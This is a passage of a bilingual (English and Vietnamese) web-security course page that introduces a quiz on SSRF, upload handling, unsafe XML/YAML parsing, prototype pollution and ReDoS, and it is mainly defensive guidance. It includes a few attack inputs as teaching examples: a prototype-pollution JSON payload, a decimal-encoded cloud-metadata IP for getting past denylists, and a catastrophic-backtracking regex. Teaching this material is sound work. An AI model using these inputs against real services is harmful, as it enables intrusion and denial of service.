    <span class="lz-k">6.1 · SSRF</span>
    <span class="lz-t">Stop internal pivoting</span>
    <span class="lz-d">Prefer eliminating user URLs or strict host allowlists; for public URLs enforce <code>https:</code>/443, check all DNS A/AAAA records (<code>{ all: true }</code>), pin the validated IP on the socket, disable redirects, enforce IMDSv2, and isolate egress.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">6.2 · Uploads</span>
    <span class="lz-t">Never run user files</span>
    <span class="lz-d">Check stream size + magic bytes + pixel limits; re-encode images (Sharp) to strip polyglots/EXIF; store on R2/S3 under UUID keys; downgrade active types on presign; verify <code>keyBelongsToUser</code> + <code>HeadObject</code> + <code>DeleteObject</code>; serve from a cookieless origin.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">6.3 · Parsing</span>
    <span class="lz-t">Parse data, never code</span>
    <span class="lz-d">Disable XML DTD/external entities in the parser (never regex); use plain JSON, <code>js-yaml</code> v4 <code>JSON_SCHEMA</code>, or SnakeYAML <code>SafeConstructor</code>; block <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code> with <code>Object.create(null)</code> and <code>Object.hasOwn()</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">6.4 · Self-DoS</span>
    <span class="lz-t">Bound CPU, RAM &amp; I/O</span>
    <span class="lz-d">Cap string length before linear regex/RE2 (never <code>Promise.race</code>); keep tight <code>express.json({ limit: '64kb', inflate: false })</code>; bound stream/gunzip bytes (413) and JSON nesting depth; clamp <code>?limit=</code> and set HTTP/DB timeouts.</span>
  </div>
</div>

<p>When reviewing any backend stack (Node.js/Express + Cloudflare R2/AWS S3 + Nginx + Spring Boot 3) during your capstone or OJT, check that all four Chapter 6 server-side layers reinforce one another:</p>

<div class="lz-stack">
  <div class="lz-layer">
    <span class="lz-k">Layer 1 · Network edge, timeouts &amp; wire limits (6.1, 6.4)</span>
    <span class="lz-v">Nginx <code>client_max_body_size</code> + header/body timeouts, Node <code>headersTimeout</code>/<code>requestTimeout</code>/<code>keepAliveTimeout</code> (65s &gt; Nginx 60s), egress firewall blocking outbound access to private CIDRs, and AWS IMDSv2 (<code>PUT</code> token + hop limit) with least-privilege IAM roles.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Layer 2 · Inbound stream, decompression &amp; upload quarantine (6.2, 6.4)</span>
    <span class="lz-v">Tight route-scoped JSON caps (<code>limit: '64kb', inflate: false</code>; Spring <code>OncePerRequestFilter</code> for JSON), bounded stream/gunzip counting returning HTTP 413, iterative JSON depth checks, magic bytes + <code>limitInputPixels</code> + Sharp re-encoding, and canonical-path verification against Zip Slip.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Layer 3 · Safe parsers, object integrity &amp; CPU bounds (6.3, 6.4)</span>
    <span class="lz-v">DTD/external entities disabled at the XML parser, <code>SafeConstructor</code> / <code>JSON_SCHEMA</code> (never <code>enableDefaultTyping()</code> or untrusted <code>ObjectInputStream</code>), strict schema validation + <code>FORBIDDEN_KEYS</code> (<code>__proto__</code>, <code>constructor</code>, <code>prototype</code>) + <code>Object.create(null)</code>, and linear regex/RE2/possessive <code>++</code> with pre-regex length caps.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Layer 4 · Outbound fetch, storage ownership &amp; query caps (6.1, 6.2, 6.4)</span>
    <span class="lz-v">Strict outbound allowlists or IP-pinned custom <code>lookup</code> with redirects disabled, presigned URLs using server-generated UUID keys + <code>safePresignContentType()</code> + <code>keyBelongsToUser</code> + <code>HeadObject</code>/<code>DeleteObject</code> cleanup, cookieless media domain with <code>nosniff</code>/<code>attachment</code>/<code>CSP: sandbox</code>, and clamped server-side pagination + DB <code>statement_timeout</code>.</span>
  </div>
</div>

<h3>Quick glossary of key terms in the quiz</h3>
<p>Several compact backend terms appear across the quiz options and explanations — scan this one-line refresher before starting the timer:</p>
<div class="kv-grid">
  <div class="kv"><span class="k">TOCTOU</span><span class="v">Time-of-Check to Time-of-Use: data is checked at step A and used at step B, but changed in between (e.g., DNS Rebinding flipping a public IP to <code>127.0.0.1</code> between <code>dns.lookup()</code> and <code>fetch()</code> — review <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>).</span></div>
  <div class="kv"><span class="k">Polyglot file</span><span class="v">A single file valid under two formats at once — such as valid <code>GIF89a</code> magic bytes followed by <code>&lt;script&gt;</code> — so magic-byte checks pass while browsers can still execute it (review <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>).</span></div>
  <div class="kv"><span class="k">SafeConstructor (SnakeYAML)</span><span class="v">YAML parser mode in Java that only constructs plain data types (<code>String</code>, <code>Map</code>, <code>List</code>) and blocks arbitrary Java class instantiation from YAML tags (review <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Lesson 6.3</a>).</span></div>
  <div class="kv"><span class="k">ObjectInputFilter (Java)</span><span class="v">Allowlist, depth, and size guardrail that restricts which classes Java's legacy <code>ObjectInputStream</code> is permitted to deserialize (review <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Lesson 6.3</a>).</span></div>
  <div class="kv"><span class="k">NFA backtracking</span><span class="v">Regex matching (used by V8 and Java <code>Pattern</code>) that explores branches and rewinds on mismatch — exploding into exponential <code>O(2^n)</code> CPU work on nested quantifiers like <code>(a+)+$</code> (review <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Lesson 6.4</a>).</span></div>
  <div class="kv"><span class="k">StreamReadConstraints (Jackson)</span><span class="v">Parser limits in Jackson/Spring Boot that cap maximum JSON nesting depth and string/number lengths during streaming parse to stop deeply nested or oversized payloads (review <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Lesson 6.4</a>).</span></div>
</div>

<h3>At work: a real pull-request review</h3>
<p>Picture an OJT sprint where a teammate opens a pull request titled <em>"Add Link Preview, avatar &amp; R2 video upload, Excel/YAML import, and username validator"</em> across an Express + Nginx + Cloudflare R2 + Spring Boot 3 codebase. Happy-path clicks work fine, yet a senior engineer blocks the PR with four Chapter 6 review comments:</p>
<ul>
<li><strong>SSRF denylist &amp; TOCTOU (6.1):</strong> <em>"Your Link Preview only blocks the strings <code>localhost</code> and <code>169.254.169.254</code>, calls <code>dns.lookup()</code> once without <code>{ all: true }</code>, and hands the raw URL back to <code>fetch()</code> with redirects enabled — decimal IPs (<code>2852039166</code>), a <code>302</code> bounce, or DNS Rebinding all hit Redis and cloud metadata! And in Spring Boot, <code>InetAddress.isSiteLocalAddress()</code> misses <code>169.254.0.0/16</code>, <code>127.0.0.0/8</code>, and CGNAT <code>100.64.0.0/10</code>. Enforce an allowlist or pin the validated IP on the socket with redirects off."</em></li>
<li><strong>Upload shortcuts &amp; R2 presign blind spot (6.2):</strong> <em>"Accepting <code>image/*</code> lets attackers upload <code>image/svg+xml</code> XSS straight onto our app origin, and <code>file-type</code> alone misses polyglots and pixel floods — allowlist PNG/JPEG/WebP, re-encode via Sharp, and move files to a cookieless bucket domain. On the R2 presign route, NEVER sign the client's <code>Content-Type</code> directly (pass through <code>safePresignContentType()</code>), and check <code>keyBelongsToUser</code> plus <code>HeadObject</code> + <code>DeleteObject</code> in <code>/complete</code> because R2 PUT does not enforce AWS S3's <code>content-length-range</code>!"</em></li>
<li><strong>Hidden XXE, SnakeYAML &amp; Prototype Pollution (6.3):</strong> <em>"Stripping <code>file://</code> with regex before parsing uploaded <code>.xlsx</code>/<code>.svg</code> XML still leaves HTTP SSRF and Billion Laughs wide open — disable DTDs directly in the parser. On Spring Boot 3.0.x, upgrade or use SnakeYAML <code>SafeConstructor</code> and drop Jackson <code>enableDefaultTyping()</code>. On Express, your <code>deepMerge</code> only skips <code>__proto__</code>, so <code>{&#34;constructor&#34;:{&#34;prototype&#34;:{&#34;isAdmin&#34;:true}}}</code> still pollutes <code>Object.prototype</code> — block <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code> and build objects with <code>Object.create(null)</code>."</em></li>
<li><strong>Event-Loop freeze &amp; invisible size traps (6.4):</strong> <em>"Wrapping <code>/^([a-zA-Z0-9]+)+$/</code> in <code>Promise.race</code> + <code>setTimeout</code> will NOT abort synchronous backtracking on Node's Event Loop (and Tomcat threads freeze too) — cap string length first and rewrite to a linear regex. Also, drop global <code>express.json({ limit: '50mb' })</code> back to <code>64kb</code> with <code>inflate: false</code> (stopping chunked/gzip bombs that slip past Nginx's <code>Content-Length</code>), clamp <code>?limit=</code> to <code>1..100</code>, and remember Spring's <code>max-http-form-post-size</code> does NOT cap JSON <code>@RequestBody</code>!"</em></li>
</ul>

<h3>What interviewers will ask</h3>
<p>These three Chapter 6 synthesis questions show up frequently in OJT and junior backend interviews — open with the crisp verdict, then name the exact defense layers:</p>
<ul>
<li><strong>"If we turn on AWS IMDSv2 and validate user URLs with <code>dns.lookup()</code> before calling <code>fetch(url)</code>, is our Link Preview feature safe from SSRF?"</strong> — No: IMDSv2 blocks simple <code>GET</code> SSRF against EC2 metadata (<code>169.254.169.254</code>), yet attackers can still pivot into internal VPC services, <code>127.0.0.1</code> admin ports, or sibling Docker containers (and run Blind SSRF port scans). Meanwhile, calling <code>dns.lookup()</code> separately from <code>fetch(url)</code> creates a TOCTOU DNS Rebinding race (TTL=0 changes IP between check and connect), misses multi-record responses without <code>{ all: true }</code>, and fails if <code>fetch()</code> follows a <code>302</code> redirect. Pin the validated IP on the outbound socket, disable redirects, cap timeout/bytes, and lock down egress firewalls.</li>
<li><strong>"Our upload API checks magic bytes with <code>file-type</code> and sends <code>X-Content-Type-Options: nosniff</code>, while our REST API only accepts JSON — what upload and parsing attacks can still hurt us?"</strong> — On uploads, magic bytes alone do not stop polyglot files, pixel-flood/Zip bombs, SVG/HTML served with server-labeled active MIME types (which <code>nosniff</code> still executes!), or native parser bugs like ExifTool (<code>CVE-2021-22204</code>) — you still need image re-encoding (Sharp), pixel/size caps, UUID keys, presign ownership + <code>HeadObject</code> checks, and a separate cookieless domain. On parsing, a "JSON-only" API still hits XXE if it parses uploaded <code>.svg</code>/<code>.xlsx</code>/<code>.docx</code>, and <code>JSON.parse()</code> preserves <code>__proto__</code> and <code>constructor</code> as own keys that trigger Prototype Pollution (<code>CWE-1321</code>) inside careless recursive merge helpers.</li>
<li><strong>"How can a tiny 5 KB HTTP request knock out a Node.js or Spring Boot API behind Nginx, and why do <code>Promise.race</code> timeouts and <code>Content-Length</code> checks fail to stop it?"</strong> — Two classic asymmetric DoS vectors: (1) a ~30-byte ReDoS string triggers exponential NFA backtracking, freezing Node's single Event Loop (where <code>Promise.race</code> + <code>setTimeout</code> cannot run until the synchronous regex returns) or exhausting Tomcat's thread pool; and (2) a 5 KB <code>Content-Encoding: gzip</code> bomb or <code>Transfer-Encoding: chunked</code> body bypasses naive <code>Content-Length</code> checks and Nginx wire limits before inflating 1,000x+ in RAM. Fix both with pre-regex length caps + linear regex/RE2, <code>inflate: false</code> (or bounded stream gunzip returning 413), iterative JSON depth limits, clamped pagination (<code>API4:2023</code>), and strict HTTP/DB timeouts.</li>
</ul>

<div class="pitfall co-tieu-de">
  <p><strong>Trap — stopping at the first "looks-safe" surface check instead of closing the underlying mechanism.</strong> Almost every missed question in Chapter 6 — and most real-world server-side bugs — comes from four half-fixes: checking URL strings or calling <code>dns.lookup()</code> once without pinning the IP and disabling <code>302</code> redirects (6.1); trusting <code>file-type</code> magic bytes, <code>nosniff</code>, or client-supplied presign <code>Content-Type</code> without re-encoding, ownership checks, and origin isolation (6.2); fighting XXE with a <code>file://</code> regex, trusting Base64 as integrity, or filtering only <code>__proto__</code> while forgetting <code>constructor.prototype</code> (6.3); and wrapping ReDoS in <code>Promise.race</code>, checking only <code>Content-Length</code>, or setting global <code>50mb</code> JSON / Tomcat form-post limits (6.4). Close each bug at the parser, socket, stream, and storage layer.</p>
</div>

<h3>How to use your score</h3>
<p>Every missed question maps straight to a Chapter 6 lesson and the real-world incidents behind it — re-run that lesson's Node.js demo before moving on to Chapter 7:</p>
<table>
  <thead>
    <tr>
      <th>Real-world milestone / CVE</th>
      <th>Key lesson</th>
      <th>Quiz &amp; review</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Capital One AWS EC2 SSRF (2019 → IMDSv2) &amp; Microsoft Exchange ProxyLogon (2021, <code>CVE-2021-26855</code>)</td>
      <td>String denylists, unpinned DNS, and redirects fail; enforce allowlists or IP pinning + no redirects + IMDSv2 + egress isolation.</td>
      <td>Q1–2 · <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a></td>
    </tr>
    <tr>
      <td>WP File Manager (2020, <code>CVE-2020-25213</code>), GitLab + ExifTool (2021, <code>CVE-2021-22205</code> / <code>22204</code>) &amp; Zip Slip (2018, <code>CWE-22</code>)</td>
      <td>Never trust client MIME/filenames or magic bytes alone; re-encode images, harden R2/S3 presign + <code>/complete</code> ownership, verify archive paths, and isolate origins.</td>
      <td>Q3–4 · <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a></td>
    </tr>
    <tr>
      <td>Apache POI XXE (<code>CVE-2014-3529</code>), Struts 2 XStream (<code>CVE-2017-9805</code>), Lodash (<code>CVE-2019-10744</code>), Kibana (<code>CVE-2019-7609</code>) &amp; SnakeYAML (<code>CVE-2022-1471</code>)</td>
      <td>Disable DTDs in the XML parser, use safe data-only parsers (<code>JSON_SCHEMA</code> / <code>SafeConstructor</code>), and block <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code>.</td>
      <td>Q5–6 · <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Lesson 6.3</a></td>
    </tr>
    <tr>
      <td>Stack Overflow ReDoS (20/07/2016), Cloudflare WAF ReDoS (02/07/2019), <code>semver</code> (<code>CVE-2022-25883</code>) &amp; <code>zbsm.zip</code> (2019)</td>
      <td>Bound length + use linear regex/RE2 (never <code>Promise.race</code>); count stream/gunzip bytes (413), bound JSON depth, and clamp <code>?limit=</code>.</td>
      <td>Q7–8 · <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Lesson 6.4</a></td>
    </tr>
  </tbody>
</table>

<div class="note-ct">
  <p><strong>Two illustrative lessons from internal student-project logs (internal engineering examples, not public incidents; no production exploitation observed):</strong></p>
  <ul>
    <li><strong>02/07/2026 (Backend GIF proxy — Q1, Q2):</strong> Moving third-party GIF lookups behind a backend proxy route kept the API key server-side — illustrating why backend proxies must hardcode the trusted partner host rather than accepting arbitrary user URLs.</li>
    <li><strong>14/11/2026 (R2 presigned upload, reproduced on a MinIO lab — Q3, Q4):</strong> Presign routes signed client-supplied HTML/SVG/JS/XML <code>Content-Type</code> into a shared media bucket, <code>/complete</code> checked only a <code>^video/</code> regex without verifying owner (allowing cleanup cron to target another user's key), and rejected oversized objects stayed in the bucket — fixed by downgrading active types via <code>safePresignContentType()</code>, enforcing <code>keyBelongsToUser</code> (403 <code>KEY_NOT_OWNED</code>), and deleting oversized objects immediately.</li>
  </ul>
</div>

<p><strong>Want deeper infrastructure context?</strong> Explore the companion <a href="/courses/object-storage">Object Storage (Cloudflare R2)</a>, <a href="/courses/cloud-aws">Cloud Fundamentals (AWS)</a>, <a href="/courses/ddos-protection">DDoS Protection &amp; Traffic Defense</a>, and <a href="/courses/spring-boot">Spring Boot</a> courses.</p>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">OWASP SSRF Prevention Cheat Sheet</span><span class="lc-sub">Production blueprint for allowlist vs. public-URL fetching, IP pinning against DNS Rebinding, redirect disabling, and network egress isolation.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📁</span>
  <span class="lc-body"><span class="lc-title">OWASP File Upload Cheat Sheet</span><span class="lc-sub">Checklist covering magic bytes, image re-encoding, UUID storage outside the webroot, Content-Disposition, and Zip Slip protection.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">OWASP XXE Prevention Cheat Sheet</span><span class="lc-sub">Exact parser flags to disable DTDs and external entities in Java DocumentBuilderFactory, Node.js, Python, and other languages.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">OWASP Deserialization Cheat Sheet</span><span class="lc-sub">Guidance on data-only formats, SnakeYAML SafeConstructor, avoiding Jackson polymorphic typing, and Java ObjectInputFilter.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">OWASP Denial of Service Cheat Sheet</span><span class="lc-sub">Defenses against ReDoS, decompression bombs, unbounded pagination, oversized JSON payloads, and Slowloris timeouts.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-6-5-lab">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Review Lab 6.5 — Chapter 6 Lab &amp; Project Milestone 6</span><span class="lc-sub">Re-run the hands-on break-and-fix lab across SSRF, file uploads, dangerous parsing, and self-inflicted DoS before moving on.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-7-1-env">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next up: Chapter 7, Lesson 7.1 — Where secrets live, and where they must not</span><span class="lc-sub">Move from server-side parsing and fetch bugs to secrets management: .env files, runtime environment variables, and secret managers.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.6 · Kiểm tra</span>
<h2>Kiểm tra độ vững Chương 6: SSRF, Tải file lên, Phân tích nguy hiểm và Tự gây DoS</h2>
<p class="lead">Tám câu hỏi tình huống đọc mã, triển khai cloud và xử lý sự cố bám sát toàn bộ Chương 6 (từ Bài 6.1 đến Bài 6.4 và Lab 6.5). Bạn có 20 phút — hãy đọc từng bộ kiểm URL, luồng tải file, cấu hình parser và giới hạn kích thước như một lập trình viên backend đang duyệt phát hành trước khi mở cho sinh viên dùng thật.</p>

<div class="callout ok">
<p><strong>Mục tiêu: đạt từ 7/8 câu trở lên.</strong> Đề không hỏi học thuộc định nghĩa suông — mỗi câu là một tình huống thực tế ở đồ án nhóm (SWP391) hoặc kỳ thực tập (OJT), kiểm tra xem bạn có bắt ra đúng lỗ vượt rào trong danh sách đen SSRF (6.1), kiểm file upload nửa vời (6.2), phân tích XML/YAML/JS nguy hiểm (6.3) và các cái bẫy tự làm treo server (6.4) hay không. Nhớ luật đạo đức xuyên suốt khoá: chỉ chạy thử kịch bản SSRF, tệp tải lên, XXE/Prototype Pollution hoặc ReDoS trên ứng dụng thử cục bộ <code>127.0.0.1</code> của chính bạn.</p>
</div>

<h3>Tự kiểm trước khi làm</h3>
<p>Trước khi bấm bắt đầu, hãy tự hỏi 6 câu ngắn sau — câu nào còn lấn cấn, mở lại đúng bài đó xem trước:</p>
<ul>
<li>Tôi có giải thích được vì sao danh sách đen chuỗi thất bại trước IP biến thể, chuyển hướng HTTP <code>302</code> và DNS Rebinding (<strong>TOCTOU</strong> — Time-of-Check to Time-of-Use: kiểm lúc A, dùng lúc B, giữa hai lúc đó dữ liệu đã bị đổi), cũng như cách ghim IP + <code>{ all: true }</code> + tắt tự theo redirect bịt kín các khe hở này không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>.</li>
<li>Tôi có giải thích được vì sao SSRF (Server-Side Request Forgery — giả mạo yêu cầu phía máy chủ) vẫn nguy hiểm trên VPS sinh viên chạy Docker Compose (và trong Blind SSRF), AWS IMDSv2 chặn được gì và KHÔNG chặn được gì, cùng lý do <code>InetAddress.isSiteLocalAddress()</code> bên Java vẫn bỏ sót nhiều dải IP nội bộ không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>.</li>
<li>Tôi có giải thích được vì sao chỉ kiểm <code>image/*</code> và magic bytes (byte nhận diện định dạng ở đầu tệp) vẫn hở trước SVG XSS, tệp polyglot (tệp đa dạng hợp lệ dưới hai định dạng cùng lúc) và bom điểm ảnh (Pixel Flood), và vì sao bắt buộc tái mã hoá bằng Sharp + lưu dưới khoá UUID trên tên miền riêng không cookie không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>.</li>
<li>Tôi có tăng cứng được Presigned URL (URL ký sẵn) trên Cloudflare R2 / AWS S3 (hạ kiểu tệp chủ động trước khi ký, kiểm chủ sở hữu khoá và kích thước thật bằng <code>HeadObject</code> + <code>DeleteObject</code> ở <code>/complete</code>) và chặn Zip Slip (<code>CWE-22</code>) không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>.</li>
<li>Tôi có giải thích được vì sao ngay cả API "chỉ nhận JSON" vẫn có thể dính XXE (XML External Entity — thực thể ngoài trong XML) qua <code>.xlsx</code>/<code>.svg</code>, vì sao regex không chặn nổi XXE hay YAML/deserialisation (giải tuần tự hoá) nguy hiểm, và cách <code>constructor.prototype</code> vượt chốt chỉ chặn <code>__proto__</code> trong Prototype Pollution (ô nhiễm nguyên mẫu) không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Bài 6.3</a>.</li>
<li>Tôi có giải thích được vì sao <code>Promise.race</code> + <code>setTimeout</code> không huỷ được ReDoS (Regular Expression Denial of Service — từ chối dịch vụ bằng biểu thức chính quy) chạy đồng bộ (và vì sao Java/Spring Boot vẫn dính ReDoS), cùng cách luồng chunked, bom giải nén gzip và phân trang <code>?limit=</code> không trần vượt qua các lớp giới hạn sơ sài không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Bài 6.4</a>.</li>
</ul>

<h3>Ôn nhanh mạch Chương 6 trong 30 giây</h3>
<p>Trong <strong>OWASP Top 10:2025</strong> (và <strong>OWASP API Security Top 10:2023</strong>), Chương 6 gắn với năm nhóm rủi ro trọng yếu:</p>
<ul>
<li><strong>A01:2025 Broken Access Control</strong> (SSRF đã được gộp vào đây từ <code>A10:2021</code>; kèm <code>API7:2023</code>): bao trùm SSRF đâm vào dịch vụ nội bộ hay metadata cloud, cùng lỗi IDOR/BOLA ở khoá <code>/complete</code> khi upload và thoát thư mục Zip Slip.</li>
<li><strong>A02:2025 Security Misconfiguration</strong> (trước là <code>A05:2021</code>): bao trùm bộ phân tích XML bật sẵn DTD/thực thể ngoài (XXE), phục vụ tệp chủ động tải lên ngay trên origin chính và thiếu trần kích thước/timeout.</li>
<li><strong>A06:2025 Insecure Design</strong> (trước là <code>A04:2021</code>): bao trùm sai lầm ngay từ khâu thiết kế — như tin tưởng luồng tải file do client điều khiển hay cho URL tuỳ ý đi thẳng vào bộ gọi mạng của máy chủ mà không cách ly.</li>
<li><strong>OWASP <code>API4:2023</code> Unrestricted Resource Consumption (Tiêu thụ tài nguyên không giới hạn)</strong> &amp; <strong>A10:2025 Mishandling of Exceptional Conditions (Xử lý sai điều kiện bất thường, mục mới 2025)</strong>: ReDoS quay lui, bom giải nén gzip và phân trang <code>?limit=</code> không trần thuộc nhóm <code>API4:2023</code> nhiều hơn (một request có thể vắt kiệt CPU, RAM hoặc I/O CSDL). Còn <code>A10:2025</code> là khi hệ thống xử lý lỗi hoặc điều kiện bất thường sai — như quá tải, hết giờ (timeout) hay dữ liệu quá khổ/dị dạng — khiến ứng dụng sập hoặc mở toang (fail-open) thay vì từ chối sạch (ví dụ không ngắt luồng quá cỡ bằng HTTP <code>413</code> hay để lại trạng thái lỗi dở dang).</li>
<li><strong>A08:2025 Software or Data Integrity Failures</strong> (<code>A08:2021</code>): bao trùm giải tuần tự hoá không an toàn (SnakeYAML 1.x, Java <code>ObjectInputStream</code>, Jackson <code>enableDefaultTyping()</code>) và trạng thái đặt phía client không có chữ ký toàn vẹn.</li>
</ul>
<p><strong>Liên tưởng đời thường:</strong> hãy hình dung Chương 6 là bốn kiểu người ngoài lừa chính nhân viên bên trong văn phòng hậu trường của bạn:</p>
<ul>
<li><strong>6.1 · SSRF:</strong> Nhét mảnh giấy qua khe lễ tân nhờ anh nhân viên đeo thẻ từ tổng (server của bạn) tự đi vào phòng máy chủ nội bộ (<code>169.254.169.254</code>, <code>127.0.0.1</code>, <code>redis:6379</code>) lấy bí mật mang ra.</li>
<li><strong>6.2 · Tải file lên:</strong> Soi an ninh hành lý sân bay — không bao giờ tin tờ nhãn dán ngoài va-li (tên tệp/MIME); phải soi X-quang ruột (magic bytes), đóng gói lại sang hộp sạch mới (tái mã hoá Sharp) và cất hành lý ở kho riêng biệt (R2/S3 trên tên miền tách rời không cookie).</li>
<li><strong>6.3 · Phân tích nguy hiểm:</strong> Đưa cho robot đọc phiếu nhập kho có gài lệnh macro (XXE, YAML/deserialize nguy hiểm), hoặc để khách lạ ghi thêm luật mới vào "Sổ Nội Quy Tổng" (<code>Object.prototype</code>) khiến mọi nhân viên mặc định làm theo.</li>
<li><strong>6.4 · Tự gây DoS:</strong> Làm tê liệt quán cà phê 1 thu ngân (Event Loop của Node.js) — hoặc chiếm kín cả 200 quầy (nhóm luồng Tomcat) — chỉ bằng một câu đố mẹo 30 ký tự (ReDoS), một viên bọt xốp hút chân không bung phồng hơn 1.000 lần (bom giải nén gzip), hoặc gọi in toàn bộ sổ kho (<code>?limit=999999</code>).</li>
</ul>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">6.1 · SSRF</span>
    <span class="lz-t">Chặn xâm nhập nội bộ</span>
    <span class="lz-d">Ưu tiên bỏ hẳn URL người dùng hoặc dùng danh sách trắng chặt; nếu buộc gọi URL công khai thì ép <code>https:</code>/443, kiểm mọi bản ghi DNS A/AAAA (<code>{ all: true }</code>), ghim IP đã duyệt vào socket, tắt redirect, bật IMDSv2 và khoá egress.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">6.2 · Tải file</span>
    <span class="lz-t">Không chạy tệp người dùng</span>
    <span class="lz-d">Giới hạn luồng + magic bytes + trần điểm ảnh; tái mã hoá ảnh (Sharp) diệt polyglot/EXIF; lưu trên R2/S3 bằng khoá UUID; hạ kiểu tệp chủ động khi ký presign; kiểm <code>keyBelongsToUser</code> + <code>HeadObject</code> + <code>DeleteObject</code>; phục vụ từ tên miền không cookie.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">6.3 · Phân tích</span>
    <span class="lz-t">Đọc dữ liệu, không chạy mã</span>
    <span class="lz-d">Tắt DTD/thực thể ngoài ngay trong parser XML (không dùng regex); dùng JSON thuần, <code>js-yaml</code> v4 <code>JSON_SCHEMA</code> hay SnakeYAML <code>SafeConstructor</code>; chặn cả <code>__proto__</code>, <code>constructor</code>, <code>prototype</code> cùng <code>Object.create(null)</code> và <code>Object.hasOwn()</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">6.4 · Tự gây DoS</span>
    <span class="lz-t">Khoá trần CPU, RAM &amp; I/O</span>
    <span class="lz-d">Chặn độ dài chuỗi trước regex tuyến tính/RE2 (không dùng <code>Promise.race</code>); giữ <code>express.json({ limit: '64kb', inflate: false })</code>; đếm byte theo luồng/gunzip (413) và trần độ sâu JSON; ép trần <code>?limit=</code> cùng timeout HTTP/CSDL.</span>
  </div>
</div>

<p>Khi review bất kỳ hệ thống backend nào (Node.js/Express + Cloudflare R2/AWS S3 + Nginx + Spring Boot 3) trong dự án xuyên suốt hay lúc đi thực tập OJT, hãy đối chiếu xem cả 4 tầng phòng thủ phía máy chủ của Chương 6 có bọc lót cho nhau hay không:</p>

<div class="lz-stack">
  <div class="lz-layer">
    <span class="lz-k">Tầng 1 · Cửa ngõ mạng, timeout &amp; trần đường dây (6.1, 6.4)</span>
    <span class="lz-v">Nginx <code>client_max_body_size</code> + timeout header/body, Node <code>headersTimeout</code>/<code>requestTimeout</code>/<code>keepAliveTimeout</code> (65s &gt; 60s mặc định của Nginx), tường lửa chiều đi (egress firewall) chặn dải mạng riêng tư, và AWS IMDSv2 (token <code>PUT</code> + giới hạn bước nhảy) kèm IAM Role quyền tối thiểu.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Tầng 2 · Luồng dữ liệu vào, giải nén &amp; kiểm dịch tệp tải lên (6.2, 6.4)</span>
    <span class="lz-v">Trần JSON chặt theo tuyến (<code>limit: '64kb', inflate: false</code>; bên Spring dùng <code>OncePerRequestFilter</code> cho JSON), đếm byte luồng/gunzip trả HTTP 413, kiểm độ sâu JSON bằng vòng lặp, magic bytes + <code>limitInputPixels</code> + tái mã hoá Sharp, và kiểm đường dẫn chuẩn hoá chống Zip Slip.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Tầng 3 · Parser an toàn, toàn vẹn đối tượng &amp; trần CPU (6.3, 6.4)</span>
    <span class="lz-v">Tắt DTD/thực thể ngoài ngay ở parser XML, <code>SafeConstructor</code> / <code>JSON_SCHEMA</code> (cấm <code>enableDefaultTyping()</code> hay <code>ObjectInputStream</code> từ nguồn lạ), kiểm lược đồ chặt + <code>FORBIDDEN_KEYS</code> (<code>__proto__</code>, <code>constructor</code>, <code>prototype</code>) + <code>Object.create(null)</code>, và regex tuyến tính/RE2/lượng từ chiếm hữu <code>++</code> kèm giới hạn độ dài trước khi chạy regex.</span>
  </div>
